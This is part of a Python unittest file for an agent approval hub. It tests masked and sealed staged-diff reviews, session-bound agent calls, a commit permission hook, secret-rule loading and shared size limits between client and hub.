    def approved(self, repo: Path, env: dict, call) -> subprocess.CompletedProcess:
        """Args:
            call: approval.request_review or verify_commit, bound to its
                arguments and the scratch rules.

        Returns:
            Its exit code, stdout and stderr as approval.py main() ends,
            run in repo under env.
        """
        here = os.getcwd()
        try:
            with mock.patch.dict(os.environ, env), mock.patch.object(staged_diff, "CACHE", self.outside / "cache.json"):
                os.chdir(repo)
                return subprocess.CompletedProcess([], 0, call(), "")
        except approval.Refused as error:
            return subprocess.CompletedProcess([], 1, "", f"refused: {error}")
        finally:
            os.chdir(here)

    def request(self, notes: Path, page: str) -> argparse.Namespace:
        message = notes.with_name("message.txt")
        message.write_text("feat: w1\n", encoding="utf-8")
        return argparse.Namespace(port=self.port, title="feat: w1", page=Path(page), notes=notes, message=message, commit=None, upstream=None, gate="pass", score="🎯 95 💥 3", agent="Skills", row=None)

    def test_approval_request_ships_the_masked_staged_diff_with_the_review_and_the_card_reads_it(self):
        repo, rules, env = self.scratch()
        notes = self.outside / "table.txt"
        notes.write_text("🎯 95 💥 3", encoding="utf-8")
        done = self.approved(repo, env, lambda: approval.request_review(self.request(notes, self.page("w1.html", PAGE)), rules, self.outside / "commits.json"))
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(self.inbox_reviews(), [])
        answer = self.prepared(done.stdout)[0]["structuredContent"]
        self.assertEqual((answer["status"], answer["url"]), ("pending", f"{self.origin}/"))
        item = next(item for item in self.snapshot()["inbox"] if item["id"] == answer["id"])
        self.assertEqual((item["kind"], item["diff"], item["agent"], item["to"]), ("review", 4, "Skills", "Skills"))
        self.assertEqual(item["rules_sha256"], staged_diff.rules_digest(rules))
        status, _, body = self.get(f"/api/diffs/review/{answer['id']}")
        self.assertEqual(status, 200, body)
        shipped = json.loads(body)["diff"]
        self.assertEqual([(entry["path"], entry["status"], entry["note"]) for entry in shipped], [("added.txt", "A", ""), ("app.py", "M", MASKED), ("gone.txt", "D", ""), ("logo.png", "B", logo_note(repo))])
        self.assertEqual(shipped[1]["patch"], APP_SHOWN)
        self.assertNotIn(b"plain-example", body)
        self.assertNotIn("plain-example", json.dumps(self.snapshot()))
        sealed = self.state / "pages" / f"{answer['id']}.review-sealed.json"
        self.assertEqual(sealed.stat().st_mode & 0o777, 0o600)
        status, _, body = self.reveal("review", answer["id"], ["app.py"], self.reveal_proof("review", answer["id"], ["app.py"], self.pin()))
        self.assertEqual((status, json.loads(body)["patches"]), (200, {"app.py": APP_CLEAR}), body)
        self.assertEqual(self.tool("review_status", {"id": answer["id"]})["structuredContent"]["tree"], git(repo, "write-tree").strip())
        for path in ("/api/diffs/review/0123456789abcdef", f"/api/diffs/ask/{answer['id']}", f"/api/diffs/decision/{answer['id']}"):
            with self.subTest(path=path):
                self.assertEqual(self.get(path)[0], 404)

    def test_approval_request_names_the_calling_session_so_the_card_row_stores_it(self):
        repo, rules, env = self.scratch()
        notes = self.outside / "table.txt"
        notes.write_text("🎯 95 💥 3", encoding="utf-8")
        done = self.approved(repo, {**env, "CLAUDE_CODE_SESSION_ID": "sess-1"}, lambda: approval.request_review(self.request(notes, self.page("w1.html", PAGE)), rules, self.outside / "commits.json"))
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(self.httpd.hub.reviews.get(self.prepared(done.stdout)[0]["structuredContent"]["id"])["agent_session"], "sess-1")

    def test_approval_request_posts_nothing_and_only_the_session_bound_to_its_agent_sends_it(self):
        repo, rules, env = self.scratch()
        notes = self.outside / "table.txt"
        notes.write_text("🎯 95 💥 3", encoding="utf-8")
        done = self.approved(repo, env, lambda: approval.request_review(self.request(notes, self.page("w1.html", PAGE)), rules, self.outside / "commits.json"))
        self.assertEqual(done.returncode, 0, done.stderr)
        descriptor = json.loads(done.stdout)
        body = Path(descriptor["path"]).read_bytes()
        self.assertEqual((Path(descriptor["path"]).stat().st_mode & 0o777, hashlib.sha256(body).hexdigest()), (0o600, descriptor["sha256"]))
        status, _, answer = self.call("POST", "/mcp", body, {"Host": self.host, "Content-Type": "application/json"})
        self.assertEqual((status, json.loads(answer)["error"]["message"]), (200, callers.UNSIGNED_CALL))
        for caller, reason in (("Stage 2.0", "names 'Skills'"), (None, callers.UNBOUND_CALL)):
            with self.subTest(caller=caller):
                refused = self.prepared(done.stdout, caller)[0]
                self.assertTrue(refused["isError"], refused)
                self.assertIn(reason, refused["content"][0]["text"])
        self.assertEqual(self.inbox_reviews(), [])
        sent = self.prepared(done.stdout, "Skills")[0]
        self.assertFalse(sent["isError"], sent)
        self.assertEqual(self.httpd.hub.reviews.get(sent["structuredContent"]["id"])["agent"], "Skills")

    def inbox_reviews(self) -> list[dict]:
        return [item for item in self.snapshot()["inbox"] if item["kind"] == "review"]

    def test_a_review_request_takes_a_diff_past_the_old_body_limit_and_refuses_a_broken_one(self):
        big = [{"path": f"f{index}.txt", "status": "A", "mode": "100644", "additions": 1, "deletions": 0, "patch": "@@ -0,0 +1 @@\n+" + "x" * 300_000, "note": ""} for index in range(5)]
        arguments = {**self.arguments("feat: big", "", self.page("big.html", PAGE)), "agent": "Skills", "diff": big}
        result = self.tool("review_request", arguments)
        self.assertFalse(result["isError"], result)
        self.assertEqual(len(json.loads(self.get(f"/api/diffs/review/{result['structuredContent']['id']}")[2])["diff"]), 5)
        good = {"path": "a", "status": "M", "mode": "100644 => 100755", "additions": 1, "deletions": 0, "patch": "@@ -1 +1 @@\n+x", "note": ""}
        hidden = [good, {**good, "path": "b", "patch": "", "note": WITHHELD}, {**good, "path": "c", "note": MASKED}]
        self.assertFalse(self.tool("review_request", {**arguments, "diff": hidden, "sealed": {"b": "@@ -1 +1 @@\n+y", "c": "@@ -1 +1 @@\n+z"}})["isError"])
        for sealed in ({"a": "x"}, {"b": 1}, ["b"], {"b": "x" * (hub_limits.SEALED_LIMIT + 1)}):
            with self.subTest(sealed=str(sealed)[:60]):
                self.assertTrue(self.tool("review_request", {**arguments, "diff": hidden, "sealed": sealed})["isError"])
        self.assertTrue(self.tool("review_request", {**{key: value for key, value in arguments.items() if key != "diff"}, "sealed": {"b": "x"}})["isError"])
        for broken in ([{**good, "status": "X"}], [{**good, "status": "B"}], [{**good, "mode": "755"}], [{**good, "note": "hidden"}], [{**good, "note": WITHHELD}], [{**good, "masked": []}],
                       [{**good, "extra": 1}], [{**good, "additions": -1}], {"a": 1}, [{**good, "path": "p" * (hub_limits.PATH_LIMIT + 1)}], [good] * (hub_limits.FILE_CAP + 1),
                       [{**good, "patch": "x" * (diffs.DIFF_LIMIT + 1)}]):
            with self.subTest(broken=str(broken)[:60]):
                self.assertTrue(self.tool("review_request", {**arguments, "diff": broken})["isError"])

    def test_approval_request_refuses_notes_past_the_hub_limit_instead_of_cutting_them(self):
        repo, rules, env = self.scratch()
        notes = self.outside / "long.txt"
        notes.write_text("x" * (hub_limits.NOTES_LIMIT + 1), encoding="utf-8")
        done = self.approved(repo, env, lambda: approval.request_review(self.request(notes, self.page("long.html", PAGE)), rules, self.outside / "commits.json"))
        self.assertEqual((done.returncode, done.stdout), (1, ""))
        self.assertIn(f"at most {hub_limits.NOTES_LIMIT}", done.stderr)

    def test_the_hook_attaches_the_staged_diff_to_a_git_commit_ask_and_nothing_to_other_commands(self):
        repo, rules, env = self.scratch()
        with mock.patch.object(staged_diff, "CACHE", self.outside / "cache.json"), mock.patch.dict(os.environ, {key: env[key] for key in ("HOME", "CLAUDE_CONFIG_DIR", "CLAUDE_PROJECT_DIR")}):
            commit = {**ASK, "command": "git commit -m 'feat: w1'", "cwd": str(repo)}
            pinned, attached = permission_hook.commit_diff(commit, rules)
            index = subprocess.run(["git", "ls-files", "-s", "-z"], cwd=repo, capture_output=True, check=True).stdout
            self.assertEqual(([entry["path"] for entry in attached["diff"]], pinned["binding"]), (["added.txt", "app.py", "gone.txt", "logo.png"], hashlib.sha256(index).hexdigest()))
            self.assertEqual(permission_hook.commit_diff({**commit, "command": "make deploy"}, rules), (None, {}))
            self.assertEqual(permission_hook.commit_diff({**commit, "tool": "Write"}, rules), (None, {}))
            self.assertEqual(permission_hook.commit_diff({**commit, "cwd": str(self.outside / "nowhere")}, rules), (None, {}))
            ask = {key: commit[key] for key in ("tool", "command", "cwd", "session", "agent")}
            ask_id, digest = permission_hook.create(f"http://{self.host}", ask, 60, permission_hook.bound_shown(permission_hook.commit_diff(ask, rules)[1], "ab" * 32, staged_diff.rules_digest(rules)), {})
        item = next(item for item in self.snapshot()["inbox"] if item["id"] == ask_id)
        self.assertEqual((item["kind"], item["diff"], item["diff_sha256"]), ("ask", 4, digest))
        self.assertEqual(signed.ask_signed(self.httpd.hub.asks.get(ask_id)), signed.signing.diff_ask_item(signed.signing.ask_item(ask_id, ask["tool"], ask["command"], ask["cwd"], ask["session"]), digest))
        status, _, body = self.get(f"/api/diffs/ask/{ask_id}")
        self.assertEqual((status, [entry["status"] for entry in json.loads(body)["diff"]]), (200, ["A", "M", "D", "B"]))
        self.assertEqual((attached["sealed"], json.loads(body)["diff"][1]["patch"]), ({"app.py": APP_CLEAR}, APP_SHOWN))
        self.assertEqual((self.state / "pages" / f"{ask_id}.ask-sealed.json").stat().st_mode & 0o777, 0o600)
        status, _, body = self.reveal("ask", ask_id, ["app.py"], self.reveal_proof("ask", ask_id, ["app.py"], self.pin()))
        self.assertEqual((status, json.loads(body)["patches"]), (200, {"app.py": APP_CLEAR}), body)
        plain = self.create_ask(ASK)
        self.assertIsNone(next(item for item in self.snapshot()["inbox"] if item["id"] == plain)["diff"])
        self.assertEqual(self.post_json("/api/asks", {**ASK, "diff": [{"path": "a"}]}, self.local())[0], 400)

    def test_an_ask_whose_encoded_body_passes_the_hub_limit_goes_without_its_diff_instead_of_a_413(self):
        wide = "\U0001f600" * (hub_limits.DIFF_LIMIT // 4 - 16)
        diff = [{"path": "wide.txt", "status": "A", "mode": "100644", "additions": 1, "deletions": 0, "patch": f"@@ -0,0 +1 @@\n+{wide}", "note": ""}]
        self.assertEqual(diffs.valid_diff(diff), diff)
        ask = {key: ASK[key] for key in ("tool", "command", "cwd", "session", "agent")}
        self.assertGreater(len(permission_hook.encoded({**ask, "timeout": 60, "diff": diff})), hub_limits.DIFF_BODY_LIMIT)
        ask_id, digest = permission_hook.create(f"http://{self.host}", ask, 60, permission_hook.bound_shown({"diff": diff}, "ab" * 32, ""), {})
        self.assertEqual((next(item for item in self.snapshot()["inbox"] if item["id"] == ask_id)["diff"], digest), (None, ""))
        small, digest = permission_hook.create(f"http://{self.host}", ask, 60, permission_hook.bound_shown({"diff": [{**diff[0], "patch": "@@ -0,0 +1 @@\n+\U0001f600"}]}, "ab" * 32, ""), {})
        self.assertEqual((next(item for item in self.snapshot()["inbox"] if item["id"] == small)["diff"], bool(digest)), (1, True))

    def test_approval_request_and_verify_refuse_when_no_secret_rule_loads(self):
        repo, rules, env = self.scratch()
        (rules / "secrets" / "test.yaml").write_text("cwe: CWE-798\nrules: [unclosed\n", encoding="utf-8")
        notes = self.outside / "broken.txt"
        notes.write_text("notes", encoding="utf-8")
        before = len(self.snapshot()["inbox"])
        done = self.approved(repo, env, lambda: approval.request_review(self.request(notes, self.page("broken.html", PAGE)), rules, self.outside / "commits.json"))
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("no MEDUSA secret rule", done.stderr)
        self.assertNotIn("--rules", done.stderr)
        self.assertEqual(len(self.snapshot()["inbox"]), before)
        record = self.outside / "record.json"
        record.write_text(json.dumps({"id": "0123456789abcdef", "status": "approved", "tree": git(repo, "write-tree").strip(), "parent": git(repo, "rev-parse", "HEAD").strip(), "diff_sha256": "x"}), encoding="utf-8")
        verify = argparse.Namespace(port=self.port, approvers=self.outside / "none.json", replay=self.outside / "replay.json", review="0123456789abcdef", gate="pass", record=record)
        done = self.approved(repo, env, lambda: approval.verify_commit(verify, rules, self.outside / "commits.json"))
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("no MEDUSA secret rule", done.stderr)

    def test_approval_takes_no_rules_option_and_loads_only_the_pinned_rules_root(self):
        commands = {
            "request": ["--title", "t", "--score", "s", "--agent", "a", "--page", "p", "--notes", "n", "--message", "m", "--gate", "pass"],
            "verify": ["--approvers", "a", "--replay", "r", "--review", "0123456789abcdef", "--gate", "pass"],
        }
        for command, given in commands.items():
            with self.subTest(command=command):
                done = subprocess.run([sys.executable, str(APPROVAL), command, "--port", "1", *given, "--rules", str(self.outside)], capture_output=True, text=True, timeout=60, check=False)
                self.assertEqual(done.returncode, 2, done.stderr)
                self.assertIn("unrecognized arguments: --rules", done.stderr)
        probe = "import sys; sys.path.insert(0, sys.argv[1]); import staged_diff; print(staged_diff.RULES_HOME); print(staged_diff.CACHE)"
        moved = {**os.environ, "HOME": str(self.outside), "XDG_CACHE_HOME": str(self.outside)}
        found = [subprocess.run([sys.executable, "-c", probe, str(HUB / "client")], env=env, capture_output=True, text=True, timeout=60, check=True).stdout for env in (dict(os.environ), moved)]
        self.assertEqual(found[1], found[0])
        self.assertNotIn(str(self.outside), found[1])


class TestSharedLimits(unittest.TestCase):
    def test_the_client_and_the_hub_take_each_limit_from_hub_limits(self):
        self.assertEqual(Path(signed.limits.__file__).resolve(), (HUB / "client" / "hub_limits.py").resolve())
        self.assertEqual((staged_diff.DIFF_LIMIT, diffs.DIFF_LIMIT, reviewing.NOTES_LIMIT), (hub_limits.DIFF_LIMIT, hub_limits.DIFF_LIMIT, hub_limits.NOTES_LIMIT))
        self.assertEqual((diffs.DIFF_BODY_LIMIT, diffs.FILE_CAP, diffs.PATH_LIMIT, fields.PATH_LIMIT, permission_hook.PATH_LIMIT), (hub_limits.DIFF_BODY_LIMIT, hub_limits.FILE_CAP, *[hub_limits.PATH_LIMIT] * 3))
        self.assertEqual((staged_diff.WITHHELD, staged_diff.MASKED, staged_diff.MASK, staged_diff.UNSHOWN, diffs.NOTES), (WITHHELD, MASKED, MASK, hub_limits.UNSHOWN, ("", WITHHELD, MASKED, *hub_limits.UNSHOWN, hub_limits.GITLINK_NOTE)))
        self.assertEqual((staged_diff.SEALED_LIMIT, diffs.SEALED_LIMIT), (hub_limits.SEALED_LIMIT, hub_limits.SEALED_LIMIT))
        self.assertTrue(fields.PATH.fullmatch("/" + "p" * (hub_limits.PATH_LIMIT - 1)))
        self.assertFalse(fields.PATH.fullmatch("/" + "p" * hub_limits.PATH_LIMIT))

    def test_the_encoded_worst_case_body_without_a_diff_fits_the_hub_body_limit_non_ascii_included(self):
        chars = ("x", "\x01", "é", " ", "\U0001f600")
        widest = {ascii_only: max(chars, key=lambda char: len(json.dumps(char, ensure_ascii=ascii_only).encode("utf-8"))) for ascii_only in (True, False)}
        self.assertEqual((widest[True], widest[False]), ("\U0001f600", "\x01"))
        ask = {name: widest[True] * limit for name, limit in permission_hook.LIMITS.items()}
        self.assertLessEqual(len(permission_hook.encoded({**ask, "timeout": float(1 << 60)})), hub_limits.DIFF_BODY_LIMIT)
        wide, path = widest[False], "/" + widest[False] * (hub_limits.PATH_LIMIT - 1)
        arguments = {"repo": path, "worktree": path, "branch": "b" * 255, "tree": "0" * 64, "title": wide * 200, "page": path, "notes": wide * hub_limits.NOTES_LIMIT,
                     "gate": "pass", "score": wide * reviewing.SCORE_LIMIT, "agent": wide * 200}
        self.assertLessEqual(len(approval.review_body(arguments)), hub_limits.DIFF_BODY_LIMIT)
        patch = "+" + widest[True] * (hub_limits.DIFF_LIMIT // 4 - 2)
        self.assertLessEqual(len(json.dumps(patch, ensure_ascii=False).encode("utf-8")), hub_limits.DIFF_LIMIT)
        self.assertGreater(len(permission_hook.encoded({"diff": [{"patch": patch}]})), hub_limits.DIFF_BODY_LIMIT)

    def test_client_module_calls_are_found_bare_and_as_attributes(self):
        found = client_calls(ast.parse('signed.client_module("a", {})\nclient_module("b", {})\nother("c")\nx.other("d")'))
        self.assertEqual([node.args[0].value for node in found], ["a", "b"])

    def test_the_hub_image_copies_every_client_module_the_hub_loads(self):
        trees = [ast.parse(path.read_text(encoding="utf-8")) for path in sorted((HUB / "kvb_orchestrator").glob("*.py"))]
        calls = [node for tree in trees for node in client_calls(tree)]
        self.assertTrue(all(node.args and isinstance(node.args[0], ast.Constant) for node in calls))
        loaded = {f"{node.args[0].value}.py" for node in calls}
        copies = [line.split()[1:] for line in (HUB / "Dockerfile").read_text(encoding="utf-8").splitlines() if line.startswith("COPY ")]
        copied = {Path(source).name for words in copies if words[-1] == "/app/client/" for source in words[:-1]}
        self.assertLessEqual({"hub_limits.py", "queue_live.py"}, loaded)
        self.assertLessEqual(loaded, copied)


if __name__ == "__main__":
    unittest.main()
